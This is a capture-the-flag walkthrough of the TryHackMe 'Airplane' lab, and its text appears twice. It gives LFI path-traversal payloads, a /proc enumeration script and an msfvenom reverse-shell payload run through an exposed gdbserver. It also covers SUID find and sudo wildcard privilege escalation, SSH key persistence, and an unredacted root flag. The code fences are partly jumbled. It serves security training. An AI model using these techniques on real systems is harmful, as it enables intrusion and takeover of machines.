---
title: "TryHackMe: Airplane"
date: "2026-12-26"
platform: ""
difficulty: "Medium"
category: ""
description: ""
editor_markdown: "Open ports:\n22 — SSH\n6048 — unidentified (later confirmed to be gdbserver )\n8000 — Werkzeug/Python web app\nService/version scan:\nnmap -T4 -n -sC -sV -Pn -p- 10.10.47.45\n\n![Screenshot 2026-12-26 180201.png](/Yassir-Dardar-Writeups/assets/images/cd1d4ed7-screenshot-2026-12-26-180201.png)\n\n![The app's \"About Airplanes\" page, served through the same page parameter — the first hint it's reading local files.](/Yassir-Dardar-Writeups/assets/images/a4f0786a-screenshot-2026-12-26-175542.png)\n\n![Found /airplane , which loads static content through ?page= — a classic Local File Inclusion (LFI) candidate.](/Yassir-Dardar-Writeups/assets/images/d9458677-screenshot-2026-12-26-180017.png)\n\n## LFI Exploitation\n\nConfirmed LFI by reading `/etc/passwd`:\n\n```\nhttp://airplane.thm:8000/airplane?page=../../../../../etc/passwd\n```\n\nThis revealed two non-system users: `hudson` and `carlos`.\n\nRead `/proc/self/environ` to confirm the web app runs as `hudson`, then pulled the app's source:\n\n```\nhttp://airplane.thm:8000/airplane?page=../../../../../home/hudson/app/app.py\n```\n\n```\n## Finding gdbserver\n\nBrute-forced `/proc/<pid>/cmdline` through the LFI to enumerate running processes:\n```\n\nimport requests\n\nfor i in range(1, 1001):\n    print(f\"\\r{i}\", end=\"\", flush=True)\n    url = f\"http://airplane.thm:8000/airplane?page=../../../../../proc/{i}/cmdline\"\n    response = requests.get(url)\n\nif response.status_code == 200:\n        content = response.text\n        if 'Page not found' not in content and content:\n            print(f\"\\r/proc/{i}/cmdline: {content}\")\n\n```\nThis revealed a process running:\n```\n\n/usr/bin/gdbserver 0.0.0.0:6048 airplane\n\n```\n## ## Foothold as hudson\n\nWith a live `gdbserver` listening on port `6048`, generated a reverse-shell ELF payload with `msfvenom`:\n```\n\nmsfvenom -p linux/x64/shell_reverse_tcp LHOST=<attacker_tun0_ip> LPORT=4444 PrependFork=true -f elf -o binary.elf\n\n```\nStarted a listener:\n```\n\nnc -lnvp 4444\n\nAttached to the remote `gdbserver` with GDB and uploaded/executed the payload:\n\n![Attaching GDB to the remote gdbserver on port 6048, uploading binary.elf, and setting it as the remote exec-file.](/Yassir-Dardar-Writeups/assets/images/d0c38b9f-screenshot-2026-12-26-180619.png)\n\ngdb\ntarget extended-remote airplane.thm:6048\nremote put binary.elf /home/hudson/binary.elf\nset remote exec-file /home/hudson/binary.elf\nrun\n\n```\nThis triggered a connect-back as `hudson` on the `nc` listener. Upgraded to a full TTY:\n```\n\npython3 -c 'import pty; pty.spawn(\"/bin/bash\")'\n\n# Ctrl+Z\n\nstty raw -echo; fg\nexport TERM=xterm\n\n## Privilege Escalation: hudson → carlos\n\n```\nEnumeration turned up a SUID binary owned by `carlos`:\n```\n\nfind / -perm -4000 -type f 2>/dev/null\n\n```\n`/usr/bin/find` had the SUID bit set. Per GTFOBins, abused it directly:\n```\n\nfind . -exec /bin/sh -p \\; -quit\nid\n\n```\nThis dropped into a shell with `euid=1000(carlos)`.\n```\n\n## Stabilizing access with an SSH key\n\nGenerated a fresh keypair on the attacking machine:\n\n![Screenshot 2026-12-26 181141.png](/Yassir-Dardar-Writeups/assets/images/caf16586-screenshot-2026-12-26-181141.png)\n\n```\nssh-keygen -t ed25519 -f id_ed25519 -N \"\"\ncat id_ed25519.pub\n```\n\n## From the find -spawned shell (as carlos), wrote the public key into carlos's own authorized_keys :\n\n```\nmkdir -p /home/carlos/.ssh\nchmod 700 /home/carlos/.ssh\necho '<id_ed25519.pub contents>' > /home/carlos/.ssh/authorized_keys\nchmod 600 /home/carlos/.ssh/authorized_keys\n```\n\n## Logged in cleanly over SSH:\n\n```\nchmod 600 id_ed25519\nssh -i id_ed25519 carlos@airplane.thm\n```\n\n## Privilege Escalation: carlos → root\n\nChecked sudo rights:\n\n```\nsudo -l\n```\n\nOutput showed:\n\n```\nUser carlos may run the following commands on airplane:\n(ALL) NOPASSWD: /usr/bin/ruby /root/*.rb\n```\n\nThe wildcard only restricts the script's name pattern, not its actual location — a classic wildcard/path-traversal sudo\nmisconfiguration. It can be defeated by writing a script outside /root and reaching it through ../ :\n\n```\necho 'exec \"/bin/sh\"' > /tmp/shell.rb\nsudo /usr/bin/ruby /root/../tmp/shell.rb\nid\n```\n\n![Screenshot 2026-12-26 181532.png](/Yassir-Dardar-Writeups/assets/images/cf6272dc-screenshot-2026-12-26-181532.png)\n\n## This drops into a root shell. Root flag:\n\n```\n190dcbeb688ce5fe029f26a1e5fce002\n```\n\n![Screenshot 2026-12-26 181653.png](/Yassir-Dardar-Writeups/assets/images/15478e95-screenshot-2026-12-26-181653.png)\n\n## Thanks for reading through this walkthrough! Have a great day :)"
---

Open ports:
22 — SSH
6048 — unidentified (later confirmed to be gdbserver )
8000 — Werkzeug/Python web app
Service/version scan:
nmap -T4 -n -sC -sV -Pn -p- 10.10.47.45

![Screenshot 2026-12-26 180201.png](/Yassir-Dardar-Writeups/assets/images/cd1d4ed7-screenshot-2026-12-26-180201.png)

![The app's "About Airplanes" page, served through the same page parameter — the first hint it's reading local files.](/Yassir-Dardar-Writeups/assets/images/a4f0786a-screenshot-2026-12-26-175542.png)

![Found /airplane , which loads static content through ?page= — a classic Local File Inclusion (LFI) candidate.](/Yassir-Dardar-Writeups/assets/images/d9458677-screenshot-2026-12-26-180017.png)

## LFI Exploitation

Confirmed LFI by reading `/etc/passwd`:

```
http://airplane.thm:8000/airplane?page=../../../../../etc/passwd
```

This revealed two non-system users: `hudson` and `carlos`.

Read `/proc/self/environ` to confirm the web app runs as `hudson`, then pulled the app's source:

```
http://airplane.thm:8000/airplane?page=../../../../../home/hudson/app/app.py
```

```
## Finding gdbserver

Brute-forced `/proc/<pid>/cmdline` through the LFI to enumerate running processes:
```

import requests

for i in range(1, 1001):
    print(f"\r{i}", end="", flush=True)
    url = f"http://airplane.thm:8000/airplane?page=../../../../../proc/{i}/cmdline"
    response = requests.get(url)

if response.status_code == 200:
        content = response.text
        if 'Page not found' not in content and content:
            print(f"\r/proc/{i}/cmdline: {content}")

```
This revealed a process running:
```

/usr/bin/gdbserver 0.0.0.0:6048 airplane

```
## ## Foothold as hudson

With a live `gdbserver` listening on port `6048`, generated a reverse-shell ELF payload with `msfvenom`:
```

msfvenom -p linux/x64/shell_reverse_tcp LHOST=<attacker_tun0_ip> LPORT=4444 PrependFork=true -f elf -o binary.elf

```
Started a listener:
```

nc -lnvp 4444

Attached to the remote `gdbserver` with GDB and uploaded/executed the payload:

![Attaching GDB to the remote gdbserver on port 6048, uploading binary.elf, and setting it as the remote exec-file.](/Yassir-Dardar-Writeups/assets/images/d0c38b9f-screenshot-2026-12-26-180619.png)

gdb
target extended-remote airplane.thm:6048
remote put binary.elf /home/hudson/binary.elf
set remote exec-file /home/hudson/binary.elf
run

```
This triggered a connect-back as `hudson` on the `nc` listener. Upgraded to a full TTY:
```

python3 -c 'import pty; pty.spawn("/bin/bash")'

# Ctrl+Z

stty raw -echo; fg
export TERM=xterm

## Privilege Escalation: hudson → carlos

```
Enumeration turned up a SUID binary owned by `carlos`:
```

find / -perm -4000 -type f 2>/dev/null

```
`/usr/bin/find` had the SUID bit set. Per GTFOBins, abused it directly:
```

find . -exec /bin/sh -p \; -quit
id

```
This dropped into a shell with `euid=1000(carlos)`.
```

## Stabilizing access with an SSH key

Generated a fresh keypair on the attacking machine:

![Screenshot 2026-12-26 181141.png](/Yassir-Dardar-Writeups/assets/images/caf16586-screenshot-2026-12-26-181141.png)

```
ssh-keygen -t ed25519 -f id_ed25519 -N ""
cat id_ed25519.pub
```

## From the find -spawned shell (as carlos), wrote the public key into carlos's own authorized_keys :

```
mkdir -p /home/carlos/.ssh
chmod 700 /home/carlos/.ssh
echo '<id_ed25519.pub contents>' > /home/carlos/.ssh/authorized_keys
chmod 600 /home/carlos/.ssh/authorized_keys
```

## Logged in cleanly over SSH:

```
chmod 600 id_ed25519
ssh -i id_ed25519 carlos@airplane.thm
```

## Privilege Escalation: carlos → root

Checked sudo rights:

```
sudo -l
```

Output showed:

```
User carlos may run the following commands on airplane:
(ALL) NOPASSWD: /usr/bin/ruby /root/*.rb
```

The wildcard only restricts the script's name pattern, not its actual location — a classic wildcard/path-traversal sudo
misconfiguration. It can be defeated by writing a script outside /root and reaching it through ../ :

```
echo 'exec "/bin/sh"' > /tmp/shell.rb
sudo /usr/bin/ruby /root/../tmp/shell.rb
id
```

![Screenshot 2026-12-26 183912.png](/Yassir-Dardar-Writeups/assets/images/8a8bb8fe-screenshot-2026-12-26-183912.png)

## This drops into a root shell. Root flag:

```
***********************************
```

![](/Yassir-Dardar-Writeups/assets/images/15478e95-screenshot-2026-12-26-181653.png)

## Thanks for reading through this walkthrough! Have a great day :)
